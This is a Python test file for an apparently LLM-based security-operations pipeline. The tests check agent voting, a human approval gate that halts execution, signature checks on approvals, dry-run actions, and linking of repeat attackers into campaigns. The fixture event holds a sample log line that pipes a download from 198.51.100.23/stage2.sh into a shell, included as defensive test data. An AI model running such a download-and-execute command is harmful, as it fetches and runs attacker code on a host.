"""End-to-end: fan-out -> vote -> tally -> report -> HARD STOP -> signed resume -> execute."""
import json

from langgraph.types import Command

from soc.actions import sign_approval
from soc.graph import Runtime
from soc.schemas import Verdict
from tests.conftest import FakeLLM

EVENT = {"event_id": "e1", "source": "auth.log", "host": "web01", "os": "linux", "src_ip": "203.0.113.45", "user": "deploy",
         "raw": "sudo: deploy COMMAND=/bin/sh -c 'curl -s http://198.51.100.23/stage2.sh | sh'",
         "artifacts": [{"kind": "file", "path": "dropper_sample.sh"}], "heuristic_score": 80, "heuristic_tags": ["download_and_execute"]}


def start(rt: Runtime, event: dict = EVENT) -> tuple[str, dict, dict]:
    iid = rt.store.create_incident(event)
    cfg = {"configurable": {"thread_id": iid}}
    out = rt.graph.invoke({"incident_id": iid, "event": event, "votes": [], "errors": []}, cfg)
    return iid, cfg, out


def test_graph_halts_at_gate_and_nothing_executes(rt: Runtime):
    iid, cfg, out = start(rt)
    assert "__interrupt__" in out                                   # physically halted
    inc = rt.store.get_incident(iid)
    assert inc["status"] == "awaiting_ceo" and inc["verdict"] == "MALICIOUS"
    acts = rt.store.list_actions(iid)
    kinds = sorted(a["kind"] for a in acts)
    assert kinds == ["block_ip", "kill_process"]                    # 127.0.0.1 + root proposals were dropped by validation
    assert all(a["status"] == "pending" for a in acts)              # staged, not executed
    assert "execution_results" not in rt.graph.get_state(cfg).values
    assert "hitl_gate" in rt.graph.get_state(cfg).next
    assert any(e["event"] == "action_rejected" for e in rt.store.list_audit(iid))
    assert len(json.loads(inc["consensus_json"])["counts"]) == 3 and "Malware analysis" in inc["report_md"]


def test_signed_approval_executes_only_approved_action_in_dry_run(rt: Runtime):
    iid, cfg, _ = start(rt)
    acts = {a["kind"]: a["action_id"] for a in rt.store.list_actions(iid)}
    ids = [acts["block_ip"]]
    payload = {"approved_action_ids": ids + ["ACT-FORGED000000000"], "note": "go", "signature": ""}
    payload["signature"] = sign_approval(rt.settings.approval_key(), iid, payload["approved_action_ids"])
    rt.graph.invoke(Command(resume=payload), cfg)
    final = {a["kind"]: a["status"] for a in rt.store.list_actions(iid)}
    assert final == {"block_ip": "dry_run", "kill_process": "rejected"}
    assert rt.store.get_incident(iid)["status"] == "closed_executed"
    assert "WOULD RUN" in json.loads(rt.store.get_action(acts["block_ip"])["result_json"])["detail"]


def test_forged_signature_is_treated_as_rejection(rt: Runtime):
    iid, cfg, _ = start(rt)
    ids = [a["action_id"] for a in rt.store.list_actions(iid)]
    rt.graph.invoke(Command(resume={"approved_action_ids": ids, "signature": "deadbeef"}), cfg)
    assert {a["status"] for a in rt.store.list_actions(iid)} == {"rejected"}
    assert rt.store.get_incident(iid)["status"] == "closed_rejected"
    assert any(l["level"] == "CRITICAL" for l in rt.store.recent_logs())


def test_unanimous_safe_never_reaches_the_ceo(rt: Runtime):
    FakeLLM.verdicts = {r: (Verdict.SAFE, 0.9) for r in ("SOC Analyst", "Threat Intelligence", "DFIR", "Offensive")}
    iid, cfg, out = start(rt)
    assert "__interrupt__" not in out and rt.store.get_incident(iid)["status"] == "closed_auto"


def test_failed_agent_abstains_and_tally_still_works(rt: Runtime):
    FakeLLM.fail_roles = {"DFIR"}
    iid, cfg, out = start(rt)
    c = json.loads(rt.store.get_incident(iid)["consensus_json"])
    assert c["valid_votes"] == 3 and c["quorum_met"]
    assert any(l["component"] == "DFIR Expert" and l["level"] == "ERROR" for l in rt.store.recent_logs())


def test_campaign_memory_links_repeat_attacker(rt: Runtime):
    a, _, _ = start(rt)
    b, _, _ = start(rt)
    assert rt.store.get_incident(a)["campaign_id"] == rt.store.get_incident(b)["campaign_id"] is not None
    assert rt.store.related_incidents([("ip", "203.0.113.45")], exclude=b)[0]["incident_id"] == a
